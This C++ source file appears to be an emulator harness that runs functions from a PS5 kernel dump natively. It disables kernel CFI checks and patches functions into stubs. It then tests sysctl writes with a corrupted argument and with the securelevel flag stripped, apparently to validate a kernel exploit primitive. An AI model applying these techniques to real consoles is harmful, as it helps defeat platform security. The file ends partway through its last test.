#include "emu.h"

// Signal handler for traverse SIGSEGV recovery (was nested function)
static volatile uint64_t s_trav_fault;
static sigjmp_buf s_trav_jmp;
static void trav_sighandler(int sig, siginfo_t *si, void *) {
    s_trav_fault = (uint64_t)si->si_addr;
    siglongjmp(s_trav_jmp, 1);
}

// name2oid SYSCTL_OUT/IN stubs (were nested functions)
static int32_t n2o_mib_out[24];
static int n2o_mib_len;
static const char *n2o_name_in;
static int n2o_name_len;

static void *n2o_sysctl_out(void *req, void *data, int len) {
    if (g_verbose)
        fprintf(stderr, "      [N2O_OUT] data=%p len=%d\n", data, len);
    if (len > 0 && data && len <= (int)sizeof(n2o_mib_out))
        memcpy(n2o_mib_out, data, len);
    n2o_mib_len = len / 4;
    return nullptr;
}
static void *n2o_sysctl_in(void *req, void *data, int len) {
    if (g_verbose)
        fprintf(stderr, "      [N2O_IN] data=%p len=%d name=\"%.*s\"\n",
                data, len, n2o_name_len, n2o_name_in);
    if (len > 0 && data && n2o_name_in)
        memcpy(data, n2o_name_in, len < n2o_name_len ? len : n2o_name_len);
    return nullptr;
}

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <firmware_dir> [-v|-vv] [key=value ...]\n", argv[0]);
        return 1;
    }

    const char *fw_dir = argv[1];
    memset(&OFF, 0, sizeof(OFF));

    for (int i = 2; i < argc; i++) {
        if (strcmp(argv[i], "-v") == 0) g_verbose = 1;
        else if (strcmp(argv[i], "-vv") == 0) g_verbose = 2;
        else if (strcmp(argv[i], "--clobber-r8") == 0) {
            g_clobber_r8 = 1;
            fprintf(stderr, "  R8/R9 clobber enabled (PS5 2.xx syscall behavior)\n");
        }
        else if (strncmp(argv[i], "--fault=", 8) == 0) {
            /* --fault=<name>:<n> — inject error on the Nth call of <name>.
               Names: socket, read, write, close, pipe2, mmap, recvfrom */
            char fname[32]; int n = 0;
            if (sscanf(argv[i]+8, "%31[^:]:%d", fname, &n) == 2 && n > 0) {
                struct { const char *name; int sysno; } fmap[] = {
                    {"socket", PS5_SYS_SOCKET}, {"read", PS5_SYS_READ},
                    {"write", PS5_SYS_WRITE}, {"close", PS5_SYS_CLOSE},
                    {"pipe2", PS5_SYS_PIPE2}, {"mmap", PS5_SYS_MMAP},
                    {"recvfrom", PS5_SYS_RECVFROM}, {NULL, 0}
                };
                for (int j = 0; fmap[j].name; j++) {
                    if (strcmp(fname, fmap[j].name) == 0) {
                        g_fault.sysno = fmap[j].sysno;
                        g_fault.call_nr = n;
                        fprintf(stderr, "  Fault injection: %s call #%d will return -1\n",
                                fname, n);
                        break;
                    }
                }
            }
        }
        else parse_offset(argv[i]);
    }

    if (OFF.timer_mgr == 0 || OFF.build_request == 0 || OFF.buf_recv == 0) {
        fprintf(stderr, "Missing required offsets. Use run_emu.py wrapper.\n");
        return 1;
    }

    /* Load full kernel data (all file-backed segments) */
    /* Set up synthetic cred chain for native kernel calls.
       securelevel=1 for jailed processes (SceShellCore). */
    /* Securelevel depends on firmware: 2.xx has securelevel=1 (jailed),
       3.00+ has securelevel=0 for SceShellCore. Detect from writable_kind:
       if SECURE bit is kept in writable_kind, securelevel must be 0. */
    int securelevel = (g_sysctl_sim.writable_kind & 0x08000000) ? 0 : 1;
    setup_sim_cred(securelevel);

    if (load_kernel_data(fw_dir)) {
        int cfi_rva = disable_kernel_cfi();
        if (cfi_rva)
            printf("  Kernel: CFI disabled (flag at RVA 0x%x)\n", cfi_rva);

        uint64_t known_oid = g_sysctl_sim.kindByte3_rva
            ? g_kernel_elf_base + g_sysctl_sim.kindByte3_rva - 0x1F : 0;
        char kelf_path[512];
        snprintf(kelf_path, sizeof(kelf_path), "%s/x86_kernel.elf", fw_dir);
        int is_raw_dump = (access(kelf_path, F_OK) != 0);
        if (is_raw_dump && g_kernel_mapped_size) {
            /* Live raw dump — tree already linked by the running kernel.
               Just find root_head by walking up from the known OID.
               Don't rebuild links — the relocated originals are correct. */
            fprintf(stderr, "  [KERNEL] live dump: finding root_head from OID\n");
            if (known_oid) {
                uint8_t *km = (uint8_t *)KERNEL_BASE;
                uint32_t oid_rva = (uint32_t)(known_oid - g_kernel_elf_base);
                uint64_t cur = *(uint64_t *)(km + oid_rva + 0x08); // parent
                for (int d = 0; d < 10 && cur > g_kernel_elf_base; d++) {
                    uint32_t crva = (uint32_t)(cur - g_kernel_elf_base);
                    if (crva + 0x40 >= g_kernel_mapped_size) break;
                    uint32_t kind = *(uint32_t *)(km + crva + 0x1C);
                    if ((kind & 0xf) != 1) {
                        g_sysctl_root_head_rva = crva;
                        break;
                    }
                    cur = *(uint64_t *)(km + crva + 0x08);
                }
                if (g_sysctl_root_head_rva)
                    fprintf(stderr, "  [KERNEL] root_head at RVA 0x%x\n", g_sysctl_root_head_rva);
            }
        } else {
            fprintf(stderr, "  [KERNEL] build_sysctl_tree(known_oid=0x%lx)\n", known_oid);
            build_sysctl_tree(known_oid);
        }
    }
    /* Verify: walk root list and kern.smp children */
    if (g_kernel_mapped_size && g_sysctl_root_head_rva) {
        uint64_t first_root = kernel_read64(g_sysctl_root_head_rva);
        fprintf(stderr, "  [KERNEL] root walk (from 0x%x):", g_sysctl_root_head_rva);
        uint64_t cur = first_root;
        int n = 0;
        while (cur > g_kernel_elf_base && n < 20) {
            uint32_t rva = (uint32_t)(cur - g_kernel_elf_base);
            if (rva + 0x40 >= g_kernel_mapped_size) { fprintf(stderr, " <OOB>"); break; }
            uint64_t name_va = kernel_read64(rva + 0x30);
            const char *name = name_va > g_kernel_elf_base
                ? kernel_string((uint32_t)(name_va - g_kernel_elf_base)) : "?";
            int32_t num = (int32_t)kernel_read32(rva + 0x18);
            fprintf(stderr, " %s(%d)", name, num);
            cur = kernel_read64(rva + 0x10);
            n++;
        }
        if (n == 0) fprintf(stderr, " (empty)");
        fprintf(stderr, "\n");
    }
    /* Verify: walk the OID linked list from kern.smp parent */
    if (g_kernel_mapped_size && g_sysctl_sim.kindByte3_rva) {
        uint32_t oid_a_tmp = g_sysctl_sim.kindByte3_rva - 0x1F;
        uint32_t parent_rva = oid_a_tmp + 0x08;
        uint64_t parent_va = kernel_read64(parent_rva);
        if (parent_va > g_kernel_elf_base) {
            uint32_t head_rva = (uint32_t)(parent_va - g_kernel_elf_base);
            uint64_t first_child = kernel_read64(head_rva);
            fprintf(stderr, "  [KERNEL] kern.smp children (walk from 0x%x):", head_rva);
            uint64_t cur = first_child;
            int n = 0;
            while (cur > g_kernel_elf_base && n < 20) {
                uint32_t rva = (uint32_t)(cur - g_kernel_elf_base);
                uint64_t name_va = kernel_read64(rva + 0x30);
                const char *name = "(?)";
                if (name_va > g_kernel_elf_base)
                    name = kernel_string((uint32_t)(name_va - g_kernel_elf_base));
                uint32_t kind = kernel_read32(rva + 0x1C);
                fprintf(stderr, " %s@0x%x(0x%x)", name, rva, kind);
                cur = kernel_read64(rva + 0x10); /* oid_link */
                n++;
            }
            fprintf(stderr, "\n");
        }
    }

    if (g_kernel_mapped_size && g_sysctl_sim.kindByte3_rva) {
        g_sysctl_sim.oid_a_rva = g_sysctl_sim.kindByte3_rva - 0x1F;
        uint8_t *kb = koid_at(g_sysctl_sim.kindByte3_rva);
        uint8_t *ds = koid_at(g_sysctl_sim.deadSink_rva);
        uint8_t kb_val = kb ? *kb : 0, ds_val = ds ? *ds : 0;
        uint32_t kind_full = koid_read32(g_sysctl_sim.oid_a_rva + 0x1C);
        uint32_t arg2_full = koid_read32(g_sysctl_sim.oid_a_rva + 0x28);
        printf("    OID A: kind=0x%08x arg2=0x%x  kb3=0x%02x ds=0x%02x\n",
               kind_full, arg2_full, kb_val, ds_val);
        printf("    cancel_count=%d\n", g_sysctl_sim.cancel_count);

        /* Stub far-call targets at their entry for the handler test.
           Full traversal stubbing happens later; this covers the direct call. */
        {
            uint64_t hva = kernel_read64(g_sysctl_sim.oid_a_rva + 0x38);
            if (hva > g_kernel_elf_base) {
                uint32_t hr = (uint32_t)(hva - g_kernel_elf_base);
                uint8_t *text = (uint8_t *)KERNEL_BASE;
                if (text[hr] == 0xE9) {
                    int32_t jr; memcpy(&jr, text+hr+1, 4); hr = hr+5+jr;
                }
                for (int j = 0; j + 5 < 0x100; j++) {
                    if (text[hr+j] != 0xE8) continue;
                    int32_t rel; memcpy(&rel, text+hr+j+1, 4);
                    uint32_t tgt = hr+j+5+rel;
                    int64_t d = (int64_t)tgt - (int64_t)hr;
                    if (d > -0x10000 && d < 0x10000) continue;
                    if (tgt+4 < g_kernel_mapped_size &&
                        (text[tgt]==0x55 || text[tgt]==0x41 || text[tgt]==0x48 ||
                         text[tgt]==0x40 || (text[tgt]>=0x50 && text[tgt]<=0x57) ||
                         text[tgt]==0xE9 || text[tgt]==0xF3)) {
                        text[tgt]=0x31; text[tgt+1]=0xC0; text[tgt+2]=0xC3;
                    }
                }
            }
        }

        /* Call the REAL sysctl_handle_int from the kernel binary.
           Read the handler pointer from the OID, convert to RVA. */
        uint64_t handler_va = kernel_read64(g_sysctl_sim.oid_a_rva + 0x38);
        uint32_t auto_handler_rva = 0;
        if (handler_va > g_kernel_elf_base && handler_va < g_kernel_elf_base + g_kernel_mapped_size)
            auto_handler_rva = (uint32_t)(handler_va - g_kernel_elf_base);
        if (g_sysctl_sim.handler_rva)
            auto_handler_rva = g_sysctl_sim.handler_rva;
        g_sysctl_sim.real_handler_rva = auto_handler_rva;

        if (auto_handler_rva) {
            printf("    Handler test (native call to kernel binary):\n");
            g_sysctl_in_value = 0;
            g_sysctl_out_value = 0;
            int rv = call_kernel_sysctl_handler(
                auto_handler_rva, g_sysctl_sim.oid_a_rva,
                g_sysctl_sim.arg1Value_rva, arg2_full, 0 /* read */);
            printf("      READ:  rv=%d value=0x%x\n", rv, g_sysctl_out_value);

            g_sysctl_in_value = 0x41414141;
            rv = call_kernel_sysctl_handler(
                auto_handler_rva, g_sysctl_sim.oid_a_rva,
                g_sysctl_sim.arg1Value_rva, arg2_full, 1 /* write */);
            printf("      WRITE: rv=%d\n", rv);

            /* Test with corrupted arg2 (0xFF from deadSink underflow) */
            g_sysctl_out_value = 0;
            rv = call_kernel_sysctl_handler(
                auto_handler_rva, g_sysctl_sim.oid_a_rva,
                g_sysctl_sim.arg1Value_rva, 0xFF, 0);
            printf("      READ (arg2=0xFF):  rv=%d value=0x%x\n", rv, g_sysctl_out_value);

            g_sysctl_in_value = 0xDEADBEEF;
            rv = call_kernel_sysctl_handler(
                auto_handler_rva, g_sysctl_sim.oid_a_rva,
                g_sysctl_sim.arg1Value_rva, 0xFF, 1);
            printf("      WRITE (arg2=0xFF): rv=%d\n", rv);

            /* Auto-detect securelevel_gt by its core byte pattern:
               48 8B 4F 30     mov rcx, [rdi+0x30]    ; ucred->cr_prison
               31 C0           xor eax, eax
               39 B1 FC000000  cmp [rcx+0xfc], esi    ; prison->pr_securelevel
               0F 9F C0        setg al
               Two variants: frameless (2.xx) starts directly;
               framed (3.00+) has push rbp; mov rbp,rsp before. */
            static const uint8_t slgt_core[] = {
                0x48,0x8B,0x4F,0x30, 0x31,0xC0, 0x39,0xB1,0xFC,0x00,0x00,0x00,
                0x0F,0x9F,0xC0
            };
            for (uint32_t s = 0; s + sizeof(slgt_core) < g_kernel_mapped_size; s++) {
                if (memcmp((void *)(KERNEL_BASE + s), slgt_core, sizeof(slgt_core)) == 0) {
                    /* Check if preceded by frame prologue (55 48 89 E5) */
                    if (s >= 4 && ((uint8_t *)KERNEL_BASE)[s-4] == 0x55 &&
                        ((uint8_t *)KERNEL_BASE)[s-3] == 0x48 &&
                        ((uint8_t *)KERNEL_BASE)[s-2] == 0x89 &&
                        ((uint8_t *)KERNEL_BASE)[s-1] == 0xE5) {
                        g_sysctl_sim.securelevel_gt_rva = s - 4;
                    } else {
                        g_sysctl_sim.securelevel_gt_rva = s;
                    }
                    break;
                }
            }
            if (g_sysctl_sim.securelevel_gt_rva) {
                typedef int (*slgt_fn)(void *ucred, int level);
                slgt_fn slgt = (slgt_fn)(KERNEL_BASE + g_sysctl_sim.securelevel_gt_rva);
                /* Test with our synthetic cred chain */
                int r0 = slgt(g_sim_ucred, 0);
                int r1 = slgt(g_sim_ucred, 1);
                printf("    securelevel_gt at RVA 0x%x (native): "
                       "gt(0)=%d gt(1)=%d (securelevel=%d)\n",
                       g_sysctl_sim.securelevel_gt_rva, r0, r1,
                       *(int *)(g_sim_prison + 0xFC));
            } else {
                printf("    securelevel_gt: not found (SECURE check not in this kernel)\n");
            }

            /* Auto-detect TraverseSysctlTreeRoot: find the function that
               loads the root list head via LEA [rip+disp]. */
            if (g_sysctl_root_head_rva) {
                uint64_t rlh_va = g_kernel_elf_base + g_sysctl_root_head_rva;
                g_traverse_rva = 0;
                uint32_t &traverse_rva = g_traverse_rva;
                uint8_t *text = (uint8_t *)KERNEL_BASE;
                for (uint32_t s = 0; s + 7 < g_kernel_mapped_size; s++) {
                    if (text[s] != 0x48 || text[s+1] != 0x8D) continue;
                    if ((text[s+2] & 0xC7) != 0x05) continue;
                    int32_t disp;
                    memcpy(&disp, text + s + 3, 4);
                    uint64_t target = g_kernel_elf_base + s + 7 + disp;
                    if (target != rlh_va) continue;
                    /* Found LEA — walk back to function prologue */
                    for (int b = 4; b < 0x200; b++) {
                        if (s < (uint32_t)b) break;
                        if (text[s-b]==0x55 && text[s-b+1]==0x48 &&
                            text[s-b+2]==0x89 && text[s-b+3]==0xe5) {
                            traverse_rva = s - b;
                            break;
                        }
                    }
                    if (traverse_rva) break;
                }
                if (traverse_rva) {
                    /* Auto-detect and stub far CALL targets at their entry points.
                       Scan traverse + its local callees, collect all unique far
                       CALL targets, then replace each target's first bytes with
                       xor eax,eax; ret.  This catches every caller automatically. */
                    uint32_t targets[256];
                    int n_targets = 0;
                    uint32_t funcs[16] = { traverse_rva };
                    int n_funcs = 1;
                    /* Discover local callees from traverse */
                    for (int j = 0; j + 5 < 0x300; j++) {
                        if (text[traverse_rva + j] != 0xE8) continue;
                        int32_t rel;
                        memcpy(&rel, text + traverse_rva + j + 1, 4);
                        uint32_t tgt = traverse_rva + j + 5 + rel;
                        int64_t d = (int64_t)tgt - (int64_t)traverse_rva;
                        if (d > 0 && d < 0x10000 && n_funcs < 16)
                            funcs[n_funcs++] = tgt;
                    }
                    /* Also add the OID handler (sysctl_handle_int) */
                    uint64_t hva = kernel_read64(g_sysctl_sim.oid_a_rva + 0x38);
                    if (hva > g_kernel_elf_base && n_funcs < 16) {
                        uint32_t hr = (uint32_t)(hva - g_kernel_elf_base);
                        if (text[hr] == 0xE9) {
                            int32_t jr; memcpy(&jr, text+hr+1, 4); hr = hr+5+jr;
                        }
                        funcs[n_funcs++] = hr;
                    }
                    /* Add the name2oid handler (for sysctlbyname support).
                       Walk root → sysctl(0) → child number=3. */
                    uint32_t n2o_handler_rva = 0;
                    {
                        uint64_t cur = kernel_read64(g_sysctl_root_head_rva);
                        while (cur > g_kernel_elf_base) {
                            uint32_t crva = (uint32_t)(cur - g_kernel_elf_base);
                            if (crva + 0x40 >= g_kernel_mapped_size) break;
                            if (kernel_read32(crva + 0x18) == 0) {
                                uint64_t ch = kernel_read64(crva);
                                if (g_verbose)
                                    printf("    sysctl(0) at RVA 0x%x, first_child=0x%lx\n",
                                           crva, ch);
                                int n2o_walk = 0;
                                while (ch > g_kernel_elf_base) {
                                    uint32_t chrva = (uint32_t)(ch - g_kernel_elf_base);
                                    if (chrva + 0x40 >= g_kernel_mapped_size) break;
                                    int32_t chnum = (int32_t)kernel_read32(chrva + 0x18);
                                    if (g_verbose && n2o_walk < 10)
                                        printf("      child #%d: num=%d\n", n2o_walk, chnum);
                                    n2o_walk++;
                                    if (chnum == 3) {
                                        uint64_t h = kernel_read64(chrva + 0x38);
                                        if (g_verbose)
                                            printf("      name2oid: handler=0x%lx base=0x%lx\n", h, (uint64_t)g_kernel_elf_base);
                                        if (h > g_kernel_elf_base) {
                                            n2o_handler_rva = (uint32_t)(h - g_kernel_elf_base);
                                            if (text[n2o_handler_rva] == 0xE9) {
                                                int32_t jr; memcpy(&jr, text+n2o_handler_rva+1, 4);
                                                n2o_handler_rva = n2o_handler_rva + 5 + jr;
                                            }
                                            if (n_funcs < 16) funcs[n_funcs++] = n2o_handler_rva;
                                        }
                                        break;
                                    }
                                    ch = kernel_read64(chrva + 0x10);
                                }
                                break;
                            }
                            cur = kernel_read64(crva + 0x10);
                        }
                    }
                    /* Collect far targets from each function */
                    for (int f = 0; f < n_funcs; f++) {
                        uint32_t base_rva = funcs[f];
                        if (!base_rva) continue;
                        for (int j = 0; j + 5 < 0x300 && base_rva + j + 5 < g_kernel_mapped_size; j++) {
                            if (text[base_rva + j] != 0xE8) continue;
                            int32_t rel;
                            memcpy(&rel, text + base_rva + j + 1, 4);
                            uint32_t tgt = base_rva + j + 5 + rel;
                            int64_t d = (int64_t)tgt - (int64_t)base_rva;
                            if (d > -0x10000 && d < 0x10000) continue;
                            if (g_sysctl_sim.securelevel_gt_rva &&
                                tgt == g_sysctl_sim.securelevel_gt_rva) continue;
                            if (tgt >= g_kernel_mapped_size) continue;
                            // Skip pure leaf functions (no far calls, no %gs).
                            // Follow JMP thunks to check the real function.
                            {
                                uint32_t check = tgt;
                                if (check + 5 < g_kernel_mapped_size && text[check] == 0xE9) {
                                    int32_t jr; memcpy(&jr, text+check+1, 4);
                                    check = check + 5 + jr;
                                }
                                int has_far = 0, has_gs = 0;
                                if (check + 0x80 < g_kernel_mapped_size) {
                                    for (int s = 0; s < 0x80; s++) {
                                        if (text[check+s] == 0xC3) break;
                                        if (text[check+s] == 0x65) has_gs = 1;
                                        if (text[check+s] == 0xE8) {
                                            int32_t r2; memcpy(&r2, text+check+s+1, 4);
                                            uint32_t t2 = check+s+5+r2;
                                            if (abs((int64_t)t2-(int64_t)check) > 0x10000) has_far = 1;
                                        }
                                    }
                                }
                                if (!has_far && !has_gs) continue;
                            }
                            int dup = 0;
                            for (int k = 0; k < n_targets; k++)
                                if (targets[k] == tgt) { dup = 1; break; }
                            if (!dup && n_targets < 256) targets[n_targets++] = tgt;
                        }
                    }
                    /* Stub each target at its entry: xor eax,eax; ret
                       Only if the target looks like a function prologue. */
                    int n_applied = 0;
                    for (int t = 0; t < n_targets; t++) {
                        uint32_t rva = targets[t];
                        if (rva + 4 >= g_kernel_mapped_size) continue;
                        uint8_t b0 = text[rva], b1 = text[rva+1];
                        int is_prologue = (b0 == 0x55) || /* push rbp */
                            (b0 == 0x41) || /* REX.B: push r8-r15, etc */
                            (b0 == 0x48) || /* REX.W: mov/sub/lea/... */
                            (b0 == 0x40) || /* REX: test, etc. */
                            (b0 >= 0x50 && b0 <= 0x57) || /* push rax-rdi */
                            (b0 == 0xF3 && b1 == 0x0F) || /* endbr64 (CET) */
                            (b0 == 0xE9) || /* jmp (thunk) */
                            (b0 == 0x31 && b1 == 0xC0); /* already stubbed */
                        if (!is_prologue) {
                            if (g_verbose)
                                printf("    SKIP target RVA 0x%x (bytes %02x %02x)\n", rva, b0, b1);
                            continue;
                        }
                        if (g_verbose)
                            printf("    STUB target RVA 0x%x (bytes %02x %02x)\n", rva, b0, b1);
                        text[rva]=0x31; text[rva+1]=0xC0; text[rva+2]=0xC3;
                        n_applied++;
                    }
                    printf("    Sysctl: %d/%d kernel functions stubbed at entry "
                           "(from %d source functions)\n", n_applied, n_targets, n_funcs);

                    /* Detect malloc/free in name2oid handler.
                       malloc: preceded by 'mov edx, 2' (BA 02 00 00 00) = M_WAITOK flag.
                       free: the next far CALL after malloc that targets a different function. */
                    uint32_t kmalloc_rva = 0, kfree_rva = 0;
                    if (g_verbose)
                        printf("    malloc detect: n2o_handler_rva=0x%x mapped=%zu\n",
                               n2o_handler_rva, g_kernel_mapped_size);
                    if (n2o_handler_rva && n2o_handler_rva + 0x200 < g_kernel_mapped_size) {
                        if (g_verbose) {
                            printf("    n2o bytes: ");
                            for (int d = 0; d < 16; d++) printf("%02x ", text[n2o_handler_rva+d]);
                            printf("...\n");
                        }
                        int n2o_calls = 0;
                        for (int j = 5; j + 5 < 0x200; j++) {
                            if (text[n2o_handler_rva+j] != 0xE8) continue;
                            int32_t rel; memcpy(&rel, text+n2o_handler_rva+j+1, 4);
                            uint32_t tgt = n2o_handler_rva+j+5+rel;
                            if (tgt >= g_kernel_mapped_size) continue;
                            int64_t d = (int64_t)tgt - (int64_t)n2o_handler_rva;
                            if (d > -0x10000 && d < 0x10000) continue;
                            n2o_calls++;
                            if (!kmalloc_rva) {
                                int found_ba = 0;
                                for (int b = 2; b < 15 && b <= j; b++) {
                                    if (text[n2o_handler_rva+j-b] == 0xBA &&
                                        text[n2o_handler_rva+j-b+1] == 0x02 &&
                                        text[n2o_handler_rva+j-b+2] == 0x00) {
                                        kmalloc_rva = tgt;
                                        found_ba = 1;
                                        break;
                                    }
                                }
                                if (g_verbose && !found_ba)
                                    printf("    n2o far CALL #%d at +0x%x → 0x%x (no BA 02 prefix)\n",
                                           n2o_calls, j, tgt);
                            } else if (!kfree_rva && tgt != kmalloc_rva) {
                                kfree_rva = tgt;
                            }
                            if (kmalloc_rva && kfree_rva) break;
                        }
                        if (g_verbose)
                            printf("    n2o scan: %d far calls, malloc=0x%x free=0x%x\n",
                                   n2o_calls, kmalloc_rva, kfree_rva);
                    }
                    if (kmalloc_rva && kfree_rva) {
                        patch_kern_trampoline(kmalloc_rva, (void *)host_kernel_malloc);
                        patch_kern_trampoline(kfree_rva, (void *)host_kernel_free);
                        printf("    kernel malloc RVA 0x%x → host\n", kmalloc_rva);
                        printf("    kernel free   RVA 0x%x → host\n", kfree_rva);
                    }
                    /* Disable inline CFI checks (ror $3; cmp; ja) in all source
                       functions. Newer kernels (13.20+) inline the CFI check
                       instead of calling cfi_slowpath. */
                    {
                        int inline_cfi = 0;
                        for (int f = 0; f < n_funcs; f++) {
                            if (funcs[f])
                                inline_cfi += disable_inline_cfi(funcs[f], 0x300);
                        }
                        if (n2o_handler_rva)
                            inline_cfi += disable_inline_cfi(n2o_handler_rva, 0x300);
                        if (inline_cfi) {
                            printf("    Disabled %d inline CFI checks\n", inline_cfi);
                            if (g_verbose && n2o_handler_rva) {
                                printf("    n2o+0x6a after patch: %02x %02x %02x %02x %02x %02x\n",
                                    text[n2o_handler_rva+0x6a], text[n2o_handler_rva+0x6b],
                                    text[n2o_handler_rva+0x6c], text[n2o_handler_rva+0x6d],
                                    text[n2o_handler_rva+0x6e], text[n2o_handler_rva+0x6f]);
                            }
                        }
                    }

                    /* Apply real kernel segment protections now that all
                       patching (stubs, trampolines, CFI disable) is done. */
                    apply_kernel_protections(fw_dir);

                    /* Call the REAL TraverseSysctlTreeRoot natively.
                       Signature varies by kernel version:
                       2.00-6.xx: traverse(mib, miblen, req) — 3 args
                       13.20+:    traverse(cookie, mib, miblen, req) — 4 args
                       Detect by checking if param1 (RDI) is saved to a register
                       used for MIB indexing vs passed to a lock function. */
                    g_traverse_4arg = 0;
                    /* Check: at +0x30, does it save RSI to R15? (49 89 F7)
                       AND at +0x1B, save RCX to stack? (48 89 8D)
                       This pattern = 4-arg version. */
                    if (text[traverse_rva+0x30]==0x49 && text[traverse_rva+0x31]==0x89 &&
                        text[traverse_rva+0x32]==0xF7 &&
                        text[traverse_rva+0x1B]==0x48 && text[traverse_rva+0x1C]==0x89 &&
                        text[traverse_rva+0x1D]==0x8D) {
                        g_traverse_4arg = 1;
                        printf("    TraverseSysctlTreeRoot: 4-arg signature detected\n");
                    }
                    typedef int (*traverse3_fn)(int *mib, int miblen, void *req);
                    typedef int (*traverse4_fn)(void *cookie, int *mib, int miblen, void *req);
                    void *traverse_ptr = (void *)(KERNEL_BASE + traverse_rva);

                    /* Build MIB for kern.smp.cpus.
                       kern = OID number at kern NODE + 0x18
                       smp = OID number at smp NODE + 0x18
                       cpus = OID number at cpus NODE + 0x18 */
                    uint32_t smp_rva = g_sysctl_sim.oid_a_rva + 0x08; /* parent field → smp */
                    uint64_t smp_va = kernel_read64(smp_rva);
                    uint32_t smp_node_rva = (smp_va > g_kernel_elf_base)
                        ? (uint32_t)(smp_va - g_kernel_elf_base) : 0;
                    uint32_t kern_rva = 0;
                    if (smp_node_rva) {
                        uint64_t kern_va = kernel_read64(smp_node_rva + 0x08);
                        kern_rva = (kern_va > g_kernel_elf_base)
                            ? (uint32_t)(kern_va - g_kernel_elf_base) : 0;
                    }

                    int mib[4];
                    mib[0] = kern_rva ? kernel_read32(kern_rva + 0x18) : 1;
                    mib[1] = smp_node_rva ? kernel_read32(smp_node_rva + 0x18) : -1;
                    mib[2] = kernel_read32(g_sysctl_sim.oid_a_rva + 0x18);
                    mib[3] = 0;
                    printf("    MIB: [%d, %d, %d]\n", mib[0], mib[1], mib[2]);

                    /* Set up sysctl_req for a READ */
                    SimSysctlReq treq;
                    memset(&treq, 0, sizeof(treq));
                    treq.td = g_sim_td;
                    treq.old_func = stub_sysctl_out;
                    treq.new_func = stub_sysctl_in;
                    g_sysctl_out_value = 0;

                    printf("    Calling TraverseSysctlTreeRoot (READ, miblen=3)...\n");
                    fflush(stdout);

                    /* SIGSEGV recovery for all traverse calls */
                    struct sigaction tsa = {}, tsa_old;
                    tsa.sa_flags = SA_SIGINFO;
                    sigemptyset(&tsa.sa_mask);
                    tsa.sa_sigaction = trav_sighandler;
                    sigaction(SIGSEGV, &tsa, &tsa_old);

                    #define CALL_TRAVERSE() (g_traverse_4arg \
                        ? ((traverse4_fn)traverse_ptr)(NULL, mib, 3, &treq) \
                        : ((traverse3_fn)traverse_ptr)(mib, 3, &treq))
                    #define SAFE_TRAVERSE(label) do { \
                        s_trav_fault = 0; \
                        int _rv; \
                        if (sigsetjmp(s_trav_jmp, 1) == 0) { _rv = CALL_TRAVERSE(); } \
                        else { _rv = -99; printf("    CRASHED at RVA 0x%lx\n", \
                            s_trav_fault >= KERNEL_BASE ? s_trav_fault - KERNEL_BASE : s_trav_fault); } \
                        rv = _rv; \
                    } while(0)

                    int rv;

                    /* 1. READ test */
                    printf("    Calling TraverseSysctlTreeRoot (READ, miblen=3)...\n");
                    fflush(stdout);
                    SAFE_TRAVERSE("READ");
                    printf("    READ:  rv=%d value=0x%x\n", rv, g_sysctl_out_value);

                    /* 2. WRITE with original kind (should fail — no CTLFLAG_ANYBODY) */
                    memset(&treq, 0, sizeof(treq));
                    treq.td = g_sim_td;
                    treq.old_func = stub_sysctl_out;
                    treq.new_func = stub_sysctl_in;
                    g_sysctl_in_value = 0x41414141;
                    treq.newp = &g_sysctl_in_value;
                    treq.newlen = 4;
                    uint32_t kind_orig = kernel_read32(g_sysctl_sim.oid_a_rva + 0x1C);
                    printf("    WRITE (kind=0x%08x, original)...\n", kind_orig);
                    SAFE_TRAVERSE("WRITE-orig");
                    printf("    → rv=%d\n", rv);

                    /* 3. WRITE with +ANYBODY +SECURE (tests securelevel enforcement) */
                    uint32_t kind_ws = kind_orig | 0x48000000;
                    *(uint32_t *)((uint8_t *)KERNEL_BASE + g_sysctl_sim.oid_a_rva + 0x1C) = kind_ws;
                    memset(&treq, 0, sizeof(treq));
                    treq.td = g_sim_td;
                    treq.old_func = stub_sysctl_out;
                    treq.new_func = stub_sysctl_in;
                    g_sysctl_in_value = 0x42424242;
                    treq.newp = &g_sysctl_in_value;
                    treq.newlen = 4;
                    printf("    WRITE (kind=0x%08x, +ANYBODY+SECURE)...\n", kind_ws);
                    SAFE_TRAVERSE("WRITE+SECURE");
                    printf("    → rv=%d %s\n", rv, rv == 1 ? "BLOCKED by securelevel" :
                           rv == 0 ? "ALLOWED (securelevel not enforced)" : "ERROR");

                    /* 4. WRITE with +ANYBODY -SECURE (bypass test) */
                    uint32_t kind_ns = (kind_orig | 0x40000000) & ~0x08000000;
                    *(uint32_t *)((uint8_t *)KERNEL_BASE + g_sysctl_sim.oid_a_rva + 0x1C) = kind_ns;
                    memset(&treq, 0, sizeof(treq));
                    treq.td = g_sim_td;
                    treq.old_func = stub_sysctl_out;
                    treq.new_func = stub_sysctl_in;
                    g_sysctl_in_value = 0x43434343;
                    treq.newp = &g_sysctl_in_value;
                    treq.newlen = 4;
                    printf("    WRITE (kind=0x%08x, +ANYBODY-SECURE)...\n", kind_ns);
                    SAFE_TRAVERSE("WRITE-SECURE");
                    printf("    → rv=%d %s\n", rv, rv == 0 ? "ALLOWED (write succeeds)" :
                           rv == 1 ? "BLOCKED (priv_check?)" : "ERROR");

                    /* Restore original kind */
                    *(uint32_t *)((uint8_t *)KERNEL_BASE + g_sysctl_sim.oid_a_rva + 0x1C) = kind_orig;

                    /* 5. Native sysctlbyname: resolve "kern.smp.cpus" via
                       the name2oid sysctl {0, 3}, then read the value.
                       This calls TraverseSysctlTreeRoot with MIB={0,3},
                       providing the name as SYSCTL_IN and receiving MIB as SYSCTL_OUT. */
                    if (kmalloc_rva && kfree_rva) {
                        const char *test_name = "kern.smp.cpus";
                        n2o_name_in = test_name;
                        n2o_name_len = strlen(test_name);
                        n2o_mib_len = 0;
                        memset(n2o_mib_out, 0, sizeof(n2o_mib_out));

                        int n2o_mib[2] = {0, 3}; /* sysctl.name2oid */
                        memset(&treq, 0, sizeof(treq));
                        treq.td = g_sim_td;
                        treq.old_func = n2o_sysctl_out;
                        treq.new_func = n2o_sysctl_in;
                        treq.newp = (void *)test_name;
                        treq.newlen = n2o_name_len;

                        printf("    sysctlbyname(\"%s\")...\n", test_name);
                        fflush(stdout);
                        s_trav_fault = 0;
                        sigaction(SIGSEGV, &tsa, NULL);
                        if (sigsetjmp(s_trav_jmp, 1) == 0) {
                            rv = g_traverse_4arg
                                ? ((traverse4_fn)traverse_ptr)(NULL, n2o_mib, 2, &treq)
                                : ((traverse3_fn)traverse_ptr)(n2o_mib, 2, &treq);
                        } else {
                            rv = -99;
